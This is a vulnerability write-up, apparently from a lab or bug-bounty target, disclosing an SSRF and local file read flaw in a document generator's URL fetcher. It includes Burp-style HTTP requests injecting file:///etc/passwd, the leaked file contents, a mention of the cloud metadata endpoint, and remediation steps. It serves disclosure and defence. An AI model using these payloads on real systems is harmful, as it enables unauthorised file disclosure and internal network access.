## Title
DocuGen - Server-Side Request Forgery (SSRF) and Local File Read via External Content Fetcher

## Description
**Affected URL:** https://print.pwnedbox.site/

A Server-Side Request Forgery (SSRF) vulnerability exists in the **Add External Content** feature on `print.pwnedbox.site`. When a user submits a `POST /` request with `fetch=1`, the server retrieves the resource specified by the user-supplied `url` parameter and renders the raw response content inside the **Content Preview** panel. Because the application validates only URL syntax without restricting dangerous URI schemes (such as `file://`) or blocking internal network destinations, an attacker can submit `file:///etc/passwd` to read arbitrary local files from the server filesystem.

## Steps to Reproduce
1. Navigate to `https://print.pwnedbox.site/` and open an invoice view (`Invoice #INV-2024-001`).
2. Under **Add External Content**, select `Company Logo`, enter a placeholder value (e.g., `test`), click **Fetch & Preview**, and intercept the `POST /` request in Burp Suite.
3. Send the captured request to Burp Repeater and modify the `url` parameter in the request body from `test` to `file:///etc/passwd` (`content_type=Company+Logo&url=file:///etc/passwd&fetch=1`).
4. Send the modified request and inspect the HTTP response body (or view the rendered page) to see the full contents of `/etc/passwd` displayed inside the **Content Preview** section.

## POC (Proof of Concept)
**Target Endpoint:** `https://print.pwnedbox.site/`

**Original HTTP Request:**
```http
POST / HTTP/2
Host: print.pwnedbox.site
Cookie: PHPSESSID=ac7343952cc6ac25daffa986080c78be
Content-Type: application/x-www-form-urlencoded
Content-Length: 42

content_type=Company+Logo&url=test&fetch=1
```

**Manipulated HTTP Request:**
```http
POST / HTTP/2
Host: print.pwnedbox.site
Cookie: PHPSESSID=ac7343952cc6ac25daffa986080c78be
Content-Type: application/x-www-form-urlencoded
Content-Length: 56

content_type=Company+Logo&url=file:///etc/passwd&fetch=1
```

**HTTP Response Snippet:**
```html
<div class="raw-panel">
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
...
</div>
```

**Visual Evidence:**
- DocuGen invoice page (`print.pwnedbox.site`) showing **Add External Content** submitting `url=test` while Burp Repeater captures `POST /`.
  <img width="1882" height="787" alt="image" src="https://github.com/user-attachments/assets/1bafefc1-aae4-41f5-bae1-59d775a56b95" /><br><br>

- Burp Repeater response for `url=file:///etc/passwd` returning `/etc/passwd` user entries inside `<div class="raw-panel">`.
  <img width="1887" height="726" alt="image" src="https://github.com/user-attachments/assets/bb01da96-cd0c-4596-98d2-3c572de460ba" /><br><br>
  
- Rendered invoice interface displaying `Status: Fetched` for `Company Logo · file:///etc/passwd` along with the contents of `/etc/passwd` in **Content Preview**.
  <img width="891" height="752" alt="image" src="https://github.com/user-attachments/assets/4eadef6b-8886-41ac-9c1e-b7a3dbaf5e25" /><br>


## Impact
Because the backend fetches arbitrary URI schemes and renders raw response contents back to the user:
- **Arbitrary Local File Disclosure:** Attackers can read sensitive local files on the server, including `/etc/passwd`, application source code, database credentials, and environment configuration files.
- **Internal Service & Cloud Metadata Exposure:** Attackers can pivot through the server to access internal services, scan internal network ports, and retrieve sensitive credentials from cloud metadata endpoints (`http://169.254.169.254/`).

## Remediation
1. **Restrict Allowed URI Schemes:** Configure the server's HTTP client (`CURLOPT_PROTOCOLS` and `CURLOPT_REDIR_PROTOCOLS`) to strictly permit only `http://` and `https://`, blocking `file://`, `gopher://`, `dict://`, and other non-HTTP schemes.
2. **Validate & Block Internal IP Addresses:** Resolve the target hostname via DNS prior to making the outbound request, reject any IP address within loopback (`127.0.0.0/8`), link-local (`169.254.0.0/16`), or private RFC 1918 ranges (`10.0.0.0/8`, `172.16.0.0/12`, `192.168.0.0/16`), and disable automatic redirects (`CURLOPT_FOLLOWLOCATION = false`).
3. **Validate Content-Type & Avoid Raw Response Output:** Verify that fetched resources for `Company Logo` match allowed image MIME types (e.g., `image/png`, `image/jpeg`) rather than rendering arbitrary raw text responses in the preview panel.
